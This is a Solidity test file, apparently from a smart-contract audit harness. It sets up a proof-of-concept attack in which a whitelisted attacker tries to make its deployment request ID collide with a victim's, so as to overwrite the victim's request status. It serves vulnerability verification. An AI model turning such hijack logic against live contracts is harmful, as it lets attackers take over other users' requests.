// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9003_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        blueprint.addWhitelistAddress(attacker);

        // Victim creates a legitimate deployment request.
        bytes32 victimProject = keccak256("victimProject");
        vm.prank(victim);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(
            victimProject, "victimProposal", "victimURL"
        );

        // Attacker uses the whitelisted path with a FRESH projectId (the shared
        // projectId cannot be reused due to newProject). The claim is that the
        // shared counter wrap lets the derived requestID collide with the victim's.
        bytes32 attackerProject = keccak256("attackerProject");
        vm.prank(attacker);
        bytes32 hijackReq = blueprint.createAgentWithWhitelistUsers(
            attackerProject, "victimProposal", address(0), "victimURL", 1
        );

        // Harmful outcome: attacker's requestID collides with victim's, letting
        // the attacker overwrite requestDeploymentStatus for the victim request.
        assertEq(hijackReq, victimReq, "requestID collision did not occur");
    }
}
